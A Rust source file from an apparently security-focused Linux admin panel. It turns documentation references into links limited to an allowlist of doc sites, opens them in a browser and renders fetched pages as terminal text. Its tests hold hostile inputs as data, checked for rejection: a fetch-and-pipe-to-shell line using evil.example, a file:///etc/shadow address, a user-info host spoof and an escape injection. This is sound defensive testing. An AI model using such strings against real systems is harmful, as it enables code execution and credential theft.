// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! References a person can open: the addresses a text names, and those behind the names every
//! administrator knows (an ATT&CK technique, a CVE, an RFC, a NIST publication, a manual page).
//!
//! | In the text | Opens |
//! |---|---|
//! | `https://docs.kernel.org/...` (a documentation site of [`HOSTS`]) | that page |
//! | `T1574.006` | the technique at attack.mitre.org |
//! | `CVE-2021-4034` | its record at cve.org |
//! | `RFC 3227` | the document at rfc-editor.org |
//! | `SP 800-86` | the publication at csrc.nist.gov |
//! | `sshd_config(5)` | the manual page (see [`man_url`]) |
//!
//! Only documentation sites are ever made clickable. The panel shows text an attacker can write
//! (log lines, command lines, unit files): an address in there must not turn into something a click
//! opens, nor may the machine under investigation fetch it.
//!
//! A click opens a box with the whole address, which can be read in the panel, copied, or opened in
//! the browser of the desktop the panel runs on ([`browser`]). The addresses on screen are also sent
//! as terminal hyperlinks (OSC 8, <https://gist.github.com/egmontkob/eb114294efbcd5adb1944c9f3cb5feda>),
//! so a terminal that knows them opens them itself, over SSH too ([`Overlay`]).

use ratatui::style::{Modifier, Style};
use ratatui::text::{Line, Span};

use crate::sys::links::Link;
use crate::ui::*;

/// The sites whose addresses are references: documentation, standards, and the projects and vendors
/// the panel's own texts and repository catalog point to. A name covers itself and its subdomains.
pub const HOSTS: &[&str] = &[
    // the kernel, manual pages, systemd, the distributions
    "docs.kernel.org",
    "man7.org",
    "manpages.debian.org",
    "manpages.ubuntu.com",
    "man.archlinux.org",
    "wiki.archlinux.org",
    "freedesktop.org",
    "docs.fedoraproject.org",
    "fedoraproject.org",
    "docs.redhat.com",
    "access.redhat.com",
    "wiki.debian.org",
    "www.debian.org",
    "documentation.ubuntu.com",
    "help.ubuntu.com",
    "wiki.almalinux.org",
    "docs.rockylinux.org",
    "documentation.suse.com",
    "wiki.cachyos.org",
    "dnf.readthedocs.io",
    "dnf5.readthedocs.io",
    // standards and security
    "attack.mitre.org",
    "d3fend.mitre.org",
    "www.cve.org",
    "rfc-editor.org",
    "csrc.nist.gov",
    "nvlpubs.nist.gov",
    "pages.nist.gov",
    "cisa.gov",
    "cisecurity.org",
    "kspp.github.io",
    "fasterdata.es.net",
    // projects the panel configures
    "openssh.com",
    "man.openbsd.org",
    "nginx.org",
    "httpd.apache.org",
    "docs.haproxy.org",
    "www.postgresql.org",
    "mariadb.com",
    "dev.mysql.com",
    "redis.io",
    "docs.docker.com",
    "docs.podman.io",
    "kubernetes.io",
    "docs.flatpak.org",
    "docs.flathub.org",
    "flathub.org",
    "chrony-project.org",
    "firewalld.org",
    "www.samba.org",
    "sssd.io",
    "sleuthkit.org",
    "volatilityfoundation.org",
    "www.elastic.co",
    "grafana.com",
    "learn.netdata.cloud",
    "documentation.wazuh.com",
    "falco.org",
    "trivy.dev",
    "tailscale.com",
    "www.zabbix.com",
    "www.mongodb.com",
    "docs.gitlab.com",
    "docs.opensearch.org",
    "learn.microsoft.com",
    "code.visualstudio.com",
    "support.plex.tv",
    "elrepo.org",
    "rpmfusion.org",
    "linrunner.de",
    "maxmind.github.io",
    "db-ip.com",
];

/// NIST publications by number: the page of the current revision.
const NIST: &[(&str, &str)] = &[
    ("800-41", "https://csrc.nist.gov/pubs/sp/800/41/r1/final"),
    ("800-52", "https://csrc.nist.gov/pubs/sp/800/52/r2/final"),
    ("800-53", "https://csrc.nist.gov/pubs/sp/800/53/r5/upd1/final"),
    ("800-61", "https://csrc.nist.gov/pubs/sp/800/61/r3/final"),
    ("800-63B", "https://pages.nist.gov/800-63-4/sp800-63b.html"),
    ("800-86", "https://csrc.nist.gov/pubs/sp/800/86/final"),
    ("800-92", "https://csrc.nist.gov/pubs/sp/800/92/final"),
    ("800-123", "https://csrc.nist.gov/pubs/sp/800/123/final"),
    ("800-128", "https://csrc.nist.gov/pubs/sp/800/128/upd1/final"),
    ("800-150", "https://csrc.nist.gov/pubs/sp/800/150/final"),
    ("800-207", "https://csrc.nist.gov/pubs/sp/800/207/final"),
    ("800-218", "https://csrc.nist.gov/pubs/sp/800/218/final"),
];

/// At most this many references are listed for one text.
const MAX: usize = 24;

/// The host of an https address, lower-case; None for anything else, one with a user name before the
/// host (`https://docs.kernel.org@evil.example/`) or one with a port.
fn host(url: &str) -> Option<String> {
    let rest = url.strip_prefix("https://")?;
    let h = &rest[..rest.find(['/', '?', '#']).unwrap_or(rest.len())];
    (!h.is_empty() && h.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-')).then(|| h.to_ascii_lowercase())
}

/// Whether `url` is on a documentation site ([`HOSTS`]).
pub fn trusted(url: &str) -> bool {
    // the panel's own pages
    let own = |base: &str| url == base || url.strip_prefix(base).is_some_and(|r| r.starts_with('/'));
    host(url).is_some_and(|h| own(env!("CARGO_PKG_REPOSITORY").trim_end_matches('/')) || own(env!("CARGO_PKG_HOMEPAGE").trim_end_matches('/')) || HOSTS.iter().any(|s| h == *s || h.strip_suffix(s).is_some_and(|p| p.ends_with('.'))))
}

/// Where a manual page is readable: man7.org for what its Linux man-pages, OpenSSH and systemd
/// collection has, Arch's for pacman's own, Debian's for everything else (its address finds the
/// package by itself).
pub fn man_url(name: &str, section: &str) -> String {
    // pages the collections below lost with the program they describe
    match name {
        "apt-key" => return "https://manpages.debian.org/bookworm/apt/apt-key.8".into(),
        "pklocalauthority" => return "https://manpages.debian.org/bullseye/policykit-1/pklocalauthority.8".into(),
        _ => {}
    }
    let digit = &section[..1];
    let arch = ["pacman", "makepkg", "mkinitcpio", "alpm", "vercmp"].iter().any(|p| name.starts_with(p));
    let man7 = ["dnf", "rpm", "yum", "proc_", "systemd-coredump", "grubby", "traceroute"].iter().any(|p| name.starts_with(p));
    if arch {
        format!("https://man.archlinux.org/man/{name}.{section}")
    } else if man7 {
        format!("https://man7.org/linux/man-pages/man{digit}/{name}.{section}.html")
    } else {
        format!("https://manpages.debian.org/{name}.{section}")
    }
}

/// An address at the start of `s`: up to a character that can't be in one, without the punctuation
/// a sentence puts after it.
fn url_at(s: &str) -> &str {
    let end = s.find(|c: char| c.is_whitespace() || c.is_control() || "\"'`<>|\\^{}…".contains(c)).unwrap_or(s.len());
    let mut u = &s[..end];
    loop {
        let t = u.trim_end_matches(['.', ',', ';', ':', '!', '?', '*']);
        // a closing bracket belongs to the address only when it opened in it
        let t = if t.ends_with(')') && t.matches('(').count() < t.matches(')').count() || t.ends_with(']') && !t.contains('[') { &t[..t.len() - 1] } else { t };
        if t.len() == u.len() {
            return u;
        }
        u = t;
    }
}

/// One word that stands for a document: its address and what it is.
fn named(word: &str) -> Option<(String, String)> {
    let digits = |s: &str, n: std::ops::RangeInclusive<usize>| n.contains(&s.len()) && s.bytes().all(|b| b.is_ascii_digit());
    // ATT&CK: T1574 or T1574.006
    if let Some(t) = word.strip_prefix('T') {
        let (id, sub) = t.split_once('.').map_or((t, None), |(a, b)| (a, Some(b)));
        if digits(id, 4..=4) && id.starts_with('1') && sub.is_none_or(|s| digits(s, 3..=3)) {
            return Some((format!("https://attack.mitre.org/techniques/{}/", word.replace('.', "/")), format!("ATT&CK technique {word}")));
        }
    }
    if let Some((y, n)) = word.strip_prefix("CVE-").and_then(|r| r.split_once('-'))
        && digits(y, 4..=4)
        && digits(n, 4..=7)
    {
        return Some((format!("https://www.cve.org/CVERecord?id={word}"), format!("the record of {word}")));
    }
    // a manual page: name(section)
    let (name, sect) = word.strip_suffix(')')?.split_once('(')?;
    let ok = name.len() > 1
        && name.starts_with(|c: char| c.is_ascii_alphabetic())
        // AC-17(2) is a NIST control
        && name.bytes().any(|b| b.is_ascii_lowercase())
        && name.bytes().all(|b| b.is_ascii_alphanumeric() || b"._@+-".contains(&b))
        && matches!(sect.as_bytes(), [b'1'..=b'8'] | [b'1'..=b'8', b'a'..=b'z']);
    ok.then(|| (man_url(name, sect), format!("manual page {word}")))
}

/// The references in `text`, in the order they appear, each once. `names`: also what names stand
/// for (techniques, manual pages...); without it only addresses, for a file's own text, where
/// `range(5)` is code.
pub fn find(text: &str, names: bool) -> Vec<Link> {
    let mut out: Vec<Link> = Vec::new();
    let mut add = |path: String, note: String| {
        if out.len() < MAX && !out.iter().any(|l| l.path == path) {
            out.push(Link { path, note });
        }
    };
    for line in text.lines() {
        let mut at = 0;
        while let Some(i) = line[at..].find("https://") {
            let u = url_at(&line[at + i..]);
            if trusted(u) {
                add(u.to_string(), host(u).unwrap_or_default());
            }
            at += i + u.len().max(8);
        }
        if !names {
            continue;
        }
        let words: Vec<&str> = line.split(|c: char| c.is_whitespace() || ",;:[]\"'`|/".contains(c)).map(|w| w.trim_end_matches(['.', '!', '?'])).filter(|w| !w.is_empty()).collect();
        for (i, w) in words.iter().enumerate() {
            // "(T1014)" and "(see sshd_config(5))": the sentence's brackets off, a page's kept
            let w = w.trim_start_matches('(');
            let w = if w.matches(')').count() > w.matches('(').count() { w.trim_end_matches(')') } else { w };
            let w = if w.contains('(') && !w.ends_with(')') { &format!("{w})") } else { w };
            if let Some((url, note)) = named(w) {
                add(url, note);
            }
            let next = words.get(i + 1).map(|n| n.trim_end_matches(')')).unwrap_or("");
            if w == "RFC" && (1..=5).contains(&next.len()) && next.bytes().all(|b| b.is_ascii_digit()) {
                add(format!("https://www.rfc-editor.org/rfc/rfc{next}"), format!("RFC {next}"));
            }
            if w == "SP"
                && let Some((n, url)) = NIST.iter().find(|(n, _)| *n == next)
            {
                add(url.to_string(), format!("NIST SP {n}"));
            }
        }
    }
    out
}

// ------------------------------------------------------------------------------- opening one

/// The desktop user whose browser can open a page: who started the panel (through sudo or not),
/// when that is a local graphical session. Never root's own: a browser doesn't belong to root.
/// (uid, its runtime directory.)
fn desktop() -> Option<(u32, String)> {
    let env = |k: &str| std::env::var(k).ok().filter(|v| !v.is_empty());
    if env("SSH_CONNECTION").is_some() || env("SSH_TTY").is_some() {
        return None;
    }
    let uid = if crate::util::is_root() { env("SUDO_UID").or_else(|| env("DOAS_UID"))?.parse().ok()? } else { crate::util::euid() };
    if uid == 0 {
        return None;
    }
    let run = format!("/run/user/{uid}");
    let shown = env("DISPLAY").is_some() || env("WAYLAND_DISPLAY").is_some() || std::path::Path::new(&run).join("wayland-0").exists();
    shown.then_some((uid, run))
}

/// Whether [`browser`] can work here.
pub fn has_browser() -> bool {
    crate::util::which("xdg-open") && desktop().is_some()
}

/// Open `url` in the desktop user's browser, as that user.
pub fn browser(url: &str) -> Result<(), String> {
    use std::os::unix::process::CommandExt;
    if !trusted(url) {
        return Err(format!("{url} isn't a documentation address"));
    }
    let (uid, run) = desktop().ok_or("no local desktop session to open a browser in: copy the address, or read it here")?;
    let mut c = if crate::util::is_root() {
        // the user's own groups and environment, through setpriv: no shell sees the address
        let gid = std::env::var("SUDO_GID").ok().and_then(|g| g.parse::<u32>().ok()).unwrap_or(uid);
        let mut c = std::process::Command::new("setpriv");
        c.args(["--reuid", &uid.to_string(), "--regid", &gid.to_string(), "--init-groups", "--reset-env", "env"]);
        c.arg(format!("XDG_RUNTIME_DIR={run}")).arg(format!("DBUS_SESSION_BUS_ADDRESS=unix:path={run}/bus"));
        for k in ["DISPLAY", "XAUTHORITY", "WAYLAND_DISPLAY", "XDG_CURRENT_DESKTOP"] {
            if let Ok(v) = std::env::var(k) {
                c.arg(format!("{k}={v}"));
            }
        }
        if std::env::var_os("WAYLAND_DISPLAY").is_none() && std::path::Path::new(&run).join("wayland-0").exists() {
            c.arg("WAYLAND_DISPLAY=wayland-0");
        }
        c.arg("xdg-open");
        c
    } else {
        std::process::Command::new("xdg-open")
    };
    use std::process::Stdio;
    let mut child = c.arg(url).stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::null()).process_group(0).spawn().map_err(|e| format!("xdg-open: {}", crate::util::plain_io(&e.to_string())))?;
    // it hands the address over and ends; some browsers stay its child, so nobody waits for it here
    std::thread::spawn(move || child.wait());
    Ok(())
}

/// Whether [`read_here`] can work: it needs curl or wget.
pub fn can_read() -> bool {
    crate::util::which("curl") || crate::util::which("wget")
}

/// Fetch `url` (a documentation site only, https all the way) and show it as text: the box's title
/// and lines. Runs on a background thread.
pub fn read_here(url: &str) -> Result<(String, Vec<Line<'static>>), String> {
    if !trusted(url) {
        return Err(format!("{url} isn't a documentation address"));
    }
    if url.ends_with(".pdf") {
        return Err("a PDF can't be shown here: open it in a browser, or copy the address".into());
    }
    let (page, frag) = url.split_once('#').map_or((url, ""), |(p, f)| (p, f));
    let wait = std::time::Duration::from_secs(25);
    let o = if !crate::util::which("curl") {
        crate::util::run_timeout(&["wget", "-q", "-O", "-", "--https-only", "--max-redirect=5", "--timeout=20", "--tries=1", page], wait)
    } else { crate::util::run_timeout(&["curl", "-q", "-fsSL", "--compressed", "--proto", "=https", "--proto-redir", "=https", "--max-redirs", "5", "--max-time", "20", "--max-filesize", "8388608", page], wait) };
    if !o.ok() {
        // wget -q says nothing at all
        let why = o.reason();
        return Err(format!("couldn't read {page}{}{why}", if why.is_empty() { "" } else { ": " }));
    }
    let (title, mut lines) = page_lines(&o.out, frag);
    let head = Line::from(Span::styled(url.to_string(), fg(CYAN)));
    lines.splice(0..0, [head, Line::from("")]);
    Ok((if title.is_empty() { page.to_string() } else { title }, lines))
}

/// The character an HTML entity names (`amp`, `#8217`, `#x2019`), or None.
fn entity(e: &str) -> Option<char> {
    if let Some(n) = e.strip_prefix('#') {
        let v = n.strip_prefix(['x', 'X']).map_or_else(|| n.parse().ok(), |h| u32::from_str_radix(h, 16).ok())?;
        return char::from_u32(v);
    }
    Some(match e {
        "amp" => '&',
        "lt" => '<',
        "gt" => '>',
        "quot" => '"',
        "apos" => '\'',
        "nbsp" | "ensp" | "emsp" | "thinsp" => ' ',
        "ndash" | "mdash" | "minus" => '-',
        "lsquo" | "rsquo" => '\'',
        "ldquo" | "rdquo" => '"',
        "hellip" => '…',
        "bull" | "middot" => '·',
        "para" => '¶',
        "copy" => '©',
        "times" => '×',
        "rarr" => '→',
        "larr" => '←',
        "le" => '≤',
        "ge" => '≥',
        "shy" | "zwnj" => '\u{200b}',
        _ => return None,
    })
}

/// An HTML page as terminal lines, and its title: headings, paragraphs, lists, tables and
/// preformatted text; scripts, styles and navigation left out. `frag`: start at the element with this
/// id. Not a browser: the text of a documentation page, readable.
pub fn page_lines(html: &str, frag: &str) -> (String, Vec<Line<'static>>) {
    // what isn't text, and what a documentation site puts around it
    const SKIP: [&str; 12] = ["script", "style", "nav", "header", "footer", "aside", "form", "svg", "button", "select", "noscript", "head"];
    let title = html.find("<title").and_then(|i| html[i..].find('>').map(|j| i + j + 1)).and_then(|i| html[i..].find('<').map(|j| &html[i..i + j])).map(|t| crate::util::sanitize(&text_of(t)).split_whitespace().collect::<Vec<_>>().join(" ")).unwrap_or_default();
    // the element asked for, else the page's main part where it says which that is
    let id = |f: &str| [format!("id=\"{f}\""), format!("id={f}>"), format!("id='{f}'"), format!("name=\"{f}\"")].into_iter().find_map(|p| html.find(&p)).and_then(|i| html[..i].rfind('<'));
    let from = (!frag.is_empty()).then(|| id(frag)).flatten().or_else(|| ["<main", "role=\"main\"", "<article", "<body"].into_iter().find_map(|p| html.find(p)).and_then(|i| html[..=i].rfind('<'))).unwrap_or(0);
    let mut out: Vec<Line<'static>> = Vec::new();
    let mut cur = String::new();
    let (mut pre, mut head, mut skip, mut list) = (0usize, 0usize, None::<(String, usize)>, 0usize);
    let mut s = &html[from..];
    let flush = |cur: &mut String, out: &mut Vec<Line<'static>>, head: usize, pre: usize| {
        let t = cur.trim_end().to_string();
        cur.clear();
        if t.trim().is_empty() {
            return;
        }
        let t = crate::util::sanitize(&t);
        out.push(Line::from(Span::styled(t, if head > 0 { bold(PURPLE) } else if pre > 0 { fg(CYAN) } else { fg(FG) })));
    };
    let gap = |out: &mut Vec<Line<'static>>| {
        if out.last().is_some_and(|l| l.width() > 0) {
            out.push(Line::from(""));
        }
    };
    while !s.is_empty() && out.len() < 20_000 {
        let Some(i) = s.find('<') else {
            if skip.is_none() {
                push_text(&mut cur, s, pre > 0);
            }
            break;
        };
        if skip.is_none() {
            let t = &s[..i];
            if pre > 0 {
                let mut parts = t.split('\n').peekable();
                while let Some(p) = parts.next() {
                    cur.push_str(&text_of(p));
                    if parts.peek().is_some() {
                        if cur.trim().is_empty() {
                            cur.clear();
                            out.push(Line::from(""));
                        } else {
                            flush(&mut cur, &mut out, head, pre);
                        }
                    }
                }
            } else {
                push_text(&mut cur, t, false);
            }
        }
        s = &s[i..];
        if let Some(r) = s.strip_prefix("<!--") {
            s = r.find("-->").map_or("", |e| &r[e + 3..]);
            continue;
        }
        let Some(e) = s.find('>') else { break };
        let tag = &s[1..e];
        s = &s[e + 1..];
        let closing = tag.starts_with('/');
        let name: String = tag.trim_start_matches('/').chars().take_while(|c| c.is_ascii_alphanumeric()).collect::<String>().to_ascii_lowercase();
        if let Some((n, depth)) = &mut skip {
            if name == *n {
                if closing {
                    *depth -= 1;
                } else if !tag.ends_with('/') {
                    *depth += 1;
                }
                if *depth == 0 {
                    skip = None;
                }
            }
            continue;
        }
        // <header> inside the article can hold its title: only the page's own is left out
        if SKIP.contains(&name.as_str()) && !closing && !tag.ends_with('/') && !(name == "header" && out.is_empty()) {
            skip = Some((name, 1));
            continue;
        }
        match name.as_str() {
            "h1" | "h2" | "h3" | "h4" | "h5" | "h6" => {
                flush(&mut cur, &mut out, head, pre);
                if closing {
                    head = head.saturating_sub(1);
                } else {
                    gap(&mut out);
                    head += 1;
                }
            }
            "p" | "div" | "section" | "table" | "blockquote" | "dl" | "main" | "article" => {
                flush(&mut cur, &mut out, head, pre);
                if matches!(name.as_str(), "p" | "table" | "dl") {
                    gap(&mut out);
                }
            }
            "br" | "tr" | "dt" => flush(&mut cur, &mut out, head, pre),
            "dd" => {
                flush(&mut cur, &mut out, head, pre);
                if !closing {
                    cur.push_str("    ");
                }
            }
            "td" | "th" if closing => cur.push_str("   "),
            "ul" | "ol" => {
                flush(&mut cur, &mut out, head, pre);
                list = if closing { list.saturating_sub(1) } else { list + 1 };
            }
            "li" => {
                flush(&mut cur, &mut out, head, pre);
                if !closing {
                    cur.push_str(&"  ".repeat(list.clamp(1, 6)));
                    cur.push_str("• ");
                }
            }
            "pre" => {
                flush(&mut cur, &mut out, head, pre);
                pre = if closing { pre.saturating_sub(1) } else { pre + 1 };
                gap(&mut out);
            }
            _ => {}
        }
    }
    flush(&mut cur, &mut out, head, pre);
    while out.last().is_some_and(|l| l.width() == 0) {
        out.pop();
    }
    if out.is_empty() {
        out.push(Line::from(Span::styled("the page has no text to show here (it is built by scripts): open it in a browser", fg(YELLOW))));
    }
    (title, out)
}

/// `t` with its entities replaced.
fn text_of(t: &str) -> String {
    let mut out = String::with_capacity(t.len());
    let mut s = t;
    while let Some(i) = s.find('&') {
        out.push_str(&s[..i]);
        s = &s[i..];
        match s[1..].find(';').filter(|e| *e <= 8).and_then(|e| entity(&s[1..=e]).map(|c| (c, e))) {
            Some((c, e)) => {
                if c != '\u{200b}' {
                    out.push(c);
                }
                s = &s[e + 2..];
            }
            None => {
                out.push('&');
                s = &s[1..];
            }
        }
    }
    out.push_str(s);
    out
}

/// Add running text to `cur`: white space collapsed to one space, as HTML does.
fn push_text(cur: &mut String, t: &str, pre: bool) {
    let t = text_of(t);
    if pre {
        cur.push_str(&t);
        return;
    }
    for c in t.chars() {
        // the mark documentation sites put behind headings for linking to them
        if c == '¶' {
            continue;
        }
        if c.is_whitespace() {
            if !cur.is_empty() && !cur.ends_with(' ') {
                cur.push(' ');
            }
        } else {
            cur.push(c);
        }
    }
}

// ------------------------------------------------------------------------------- terminal hyperlinks

/// Whether the terminal gets hyperlinks: not the Linux console, a dumb terminal, or with
/// CTRLPANEL_LINKS=off. Others that don't know them ignore them.
pub fn hyperlinks() -> bool {
    let off = |v: &str| matches!(v.to_ascii_lowercase().as_str(), "off" | "0" | "no" | "false");
    !matches!(std::env::var("TERM").as_deref(), Ok("linux" | "dumb" | "vt100" | "vt220") | Err(_)) && !std::env::var("CTRLPANEL_LINKS").is_ok_and(|v| off(&v))
}

/// The documentation addresses on screen, as escape sequences to write after a frame: ratatui draws
/// cells, and a cell can't carry a hyperlink, so the cells of each address are written once more,
/// inside one.
#[derive(Default)]
pub struct Overlay {
    /// What was written last: the same addresses in the same places aren't written again unless the
    /// frame around them was redrawn.
    last: String,
    /// The size it was written for: after a resize the whole screen is drawn anew.
    area: ratatui::layout::Rect,
}

impl Overlay {
    /// The sequences for the addresses in `buf`; `known` are addresses the screen may show cut off
    /// (the open box's references), which complete one.
    pub fn frame(&mut self, buf: &ratatui::buffer::Buffer, known: &[Link]) -> String {
        let mut out = String::new();
        for (x, y, n, url) in on_screen(buf, known) {
            out.push_str(&format!("\x1b[{};{}H\x1b]8;;{url}\x1b\\", y + 1, x + 1));
            let mut style: Option<Style> = None;
            for i in 0..n {
                let c = &buf[(x + i, y)];
                let st = Style::new().fg(c.fg).bg(c.bg).add_modifier(c.modifier);
                if style != Some(st) {
                    out.push_str(&sgr(st));
                    style = Some(st);
                }
                out.push_str(c.symbol());
            }
            out.push_str("\x1b]8;;\x1b\\\x1b[0m");
        }
        if out == self.last && buf.area == self.area {
            return String::new();
        }
        self.last.clone_from(&out);
        self.area = buf.area;
        if out.is_empty() { out } else { format!("\x1b7{out}\x1b8") }
    }
}

/// The documentation addresses a frame shows: column, row, cells, and the whole address.
pub fn on_screen(buf: &ratatui::buffer::Buffer, known: &[Link]) -> Vec<(u16, u16, u16, String)> {
    let a = buf.area;
    let mut v = Vec::new();
    for y in a.y..a.y + a.height {
        // one char per cell, so a place in the text is a place on the row
        let row: Vec<char> = (a.x..a.x + a.width).map(|x| buf[(x, y)].symbol().chars().next().unwrap_or(' ')).collect();
        let mut x = 0;
        while x + 8 < row.len() {
            if row[x] != 'h' || row[x..x + 8].iter().collect::<String>() != "https://" {
                x += 1;
                continue;
            }
            let end = (x..row.len()).find(|i| row[*i].is_whitespace() || "│║▏▐█".contains(row[*i])).unwrap_or(row.len());
            let s: String = row[x..end].iter().collect();
            let shown = url_at(&s);
            // cut short, by the box's edge or with …: the whole address, where it is known
            let cut = s[shown.len()..].starts_with('…');
            let whole = known.iter().map(|l| &l.path).find(|p| p.as_str() == shown).or_else(|| known.iter().map(|l| &l.path).find(|p| p.starts_with(shown)));
            let url = match whole {
                Some(p) => p.clone(),
                None if !cut => shown.to_string(),
                None => String::new(),
            };
            if trusted(&url) {
                v.push((a.x + x as u16, y, shown.chars().count() as u16, url));
            }
            x = end;
        }
    }
    v
}

/// The escape sequence that sets a cell's style.
fn sgr(s: Style) -> String {
    use ratatui::style::Color;
    let mut o = String::from("\x1b[0");
    for (m, n) in [(Modifier::BOLD, 1), (Modifier::DIM, 2), (Modifier::ITALIC, 3), (Modifier::UNDERLINED, 4), (Modifier::REVERSED, 7)] {
        if s.add_modifier.contains(m) {
            o.push_str(&format!(";{n}"));
        }
    }
    for (c, base) in [(s.fg, 38), (s.bg, 48)] {
        match c {
            Some(Color::Rgb(r, g, b)) => o.push_str(&format!(";{base};2;{r};{g};{b}")),
            Some(Color::Indexed(i)) => o.push_str(&format!(";{base};5;{i}")),
            _ => {}
        }
    }
    o.push('m');
    o
}

#[cfg(test)]
mod tests {
    use super::*;

    fn urls(t: &str) -> Vec<String> {
        find(t, true).into_iter().map(|l| l.path).collect()
    }

    #[test]
    fn names_become_addresses() {
        assert_eq!(urls("preload (T1574.006), see ld.so(8)."), ["https://attack.mitre.org/techniques/T1574/006/", "https://manpages.debian.org/ld.so.8"]);
        assert_eq!(urls("RFC 3227, NIST SP 800-86; CVE-2021-4034"), ["https://www.rfc-editor.org/rfc/rfc3227", "https://csrc.nist.gov/pubs/sp/800/86/final", "https://www.cve.org/CVERecord?id=CVE-2021-4034"]);
        assert_eq!(urls("(see dnf.conf(5))"), ["https://man7.org/linux/man-pages/man5/dnf.conf.5.html"]);
        assert_eq!(urls("pacman.conf(5): IgnorePkg"), ["https://man.archlinux.org/man/pacman.conf.5"]);
        assert_eq!(urls("Values are in https://docs.kernel.org/admin-guide/sysctl/vm.html."), ["https://docs.kernel.org/admin-guide/sysctl/vm.html"]);
        // not names of anything
        for t in ["T14", "T21574", "T1574.06", "f(0)", "x(9)", "RFC", "SP 801-1", "AC-17(2)", "CVE-20-1", "size (4)", "T1574006"] {
            assert!(urls(t).is_empty(), "{t}: {:?}", urls(t));
        }
        // a file's own text: addresses only
        assert_eq!(find("for i in range(5): # https://docs.kernel.org/x", false).len(), 1);
        // each once, and not without end
        assert_eq!(urls(&"T1014 ".repeat(50)).len(), 1);
        assert_eq!(urls(&(0..60).map(|i| format!("RFC {} ", 1000 + i)).collect::<String>()).len(), MAX);
    }

    #[test]
    fn only_documentation_sites_open() {
        for u in ["https://docs.kernel.org/x", "https://www.freedesktop.org/software/systemd/man/latest/x.html", "https://DOCS.KERNEL.ORG/"] {
            assert!(trusted(u), "{u}");
        }
        for u in [
            "http://docs.kernel.org/x",
            "https://evil.example/",
            "https://docs.kernel.org.evil.example/",
            "https://evildocs.kernel.org/",
            "https://notman7.org/",
            "https://docs.kernel.org@evil.example/",
            "https://docs.kernel.org:8443/",
            "https://",
            "file:///etc/shadow",
            "https://docs.kernel.org\u{1b}]0;x/",
        ] {
            assert!(!trusted(u), "{u}");
        }
        // an attacker's address in a log line is text
        assert!(urls("GET https://evil.example/x.sh | sh").is_empty());
        assert!(browser("https://evil.example/").is_err() && read_here("https://evil.example/").is_err());
    }

    #[test]
    fn addresses_end_where_they_end() {
        for (t, u) in [("https://a.b/c).", "https://a.b/c"), ("https://a.b/c_(d)", "https://a.b/c_(d)"), ("https://a.b/c, and", "https://a.b/c"), ("https://a.b/c'", "https://a.b/c"), ("https://a.b/c…", "https://a.b/c")] {
            assert_eq!(url_at(t), u, "{t}");
        }
    }

    #[test]
    fn the_frame_s_addresses_become_hyperlinks() {
        use ratatui::buffer::Buffer;
        use ratatui::layout::Rect;
        let mut b = Buffer::empty(Rect::new(0, 0, 60, 3));
        b.set_string(2, 0, "see https://docs.kernel.org/a. and", fg(CYAN));
        b.set_string(2, 1, "│https://evil.example/ │", fg(CYAN));
        b.set_string(2, 2, "https://docs.kernel.org/admin-gu… 1", fg(CYAN));
        let full = Link { path: "https://docs.kernel.org/admin-guide/x.html".into(), note: String::new() };
        let on = on_screen(&b, &[]);
        assert_eq!(on, [(6, 0, 25, "https://docs.kernel.org/a".to_string())], "a cut address isn't guessed");
        assert_eq!(on_screen(&b, std::slice::from_ref(&full))[1], (2, 2, 32, full.path.clone()));
        let mut o = Overlay::default();
        let s = o.frame(&b, &[]);
        assert!(s.contains("\x1b[1;7H\x1b]8;;https://docs.kernel.org/a\x1b\\") && s.starts_with("\x1b7") && s.ends_with("\x1b8"), "{s:?}");
        assert!(!s.contains("evil"));
        assert!(o.frame(&b, &[]).is_empty(), "the same frame isn't written twice");
        let mut wider = Buffer::empty(Rect::new(0, 0, 61, 3));
        wider.set_string(2, 0, "see https://docs.kernel.org/a. and", fg(CYAN));
        assert!(!o.frame(&wider, &[]).is_empty(), "a resized screen is drawn anew");
    }

    /// Every reference the panel's own texts make, one per line, for checking that each still answers
    /// (tests/e2e/ref_urls.py runs it).
    #[test]
    #[ignore = "prints the references for tests/e2e/ref_urls.py"]
    fn print_references() {
        let mut texts = vec![crate::guide::TEXT.to_string()];
        texts.extend(crate::sys::tuning::KNOBS.iter().map(|k| format!("{} {} {}", k.about, k.values, k.doc)));
        for c in crate::security::catalog::all() {
            texts.push([c.title, c.why, c.risk, c.refs.other, crate::security::learn::more(c.id)].join("\n"));
        }
        texts.extend(crate::sys::sysset::ITEMS.iter().map(|i| format!("{}\n{}", i.about, i.manual())));
        for t in texts {
            for l in t.lines() {
                for r in find(l, true) {
                    println!("REF {}", r.path);
                }
            }
        }
    }

    #[test]
    fn a_page_reads_as_text() {
        let html = "<html><head><title>vm &mdash; docs</title><style>p{}</style></head><body><nav><a>menu</a></nav><main><h1>Swap<a>¶</a></h1><p>How <b>readily</b>\n  memory &lt;x&gt; goes.</p><ul><li>one</li><li>two</li></ul><pre>a  b\n\n  c</pre><script>alert(1)</script><h2 id=\"y\">Next</h2><p>end\u{1b}[31m</p></main><footer>f</footer></body></html>";
        let (t, l) = page_lines(html, "");
        let text: Vec<String> = l.iter().map(|l| l.to_string()).collect();
        assert_eq!(t, "vm - docs");
        assert_eq!(text[0], "Swap");
        assert!(text.contains(&"How readily memory <x> goes.".to_string()), "{text:?}");
        assert!(text.contains(&"  • one".to_string()) && text.contains(&"a  b".to_string()) && text.contains(&"  c".to_string()), "{text:?}");
        assert!(!text.iter().any(|x| x.contains("menu") || x.contains("alert") || x.contains('\u{1b}') || x == "f"), "{text:?}");
        assert_eq!(page_lines(html, "y").1[0].to_string(), "Next", "starts at the section asked for");
        assert!(page_lines("<body><script>x</script></body>", "").1[0].to_string().contains("no text"));
        // cut off anywhere, or not HTML at all: no panic
        for i in 0..html.len() {
            if html.is_char_boundary(i) {
                page_lines(&html[..i], "y");
                page_lines(&html[i..], "");
            }
        }
    }
}
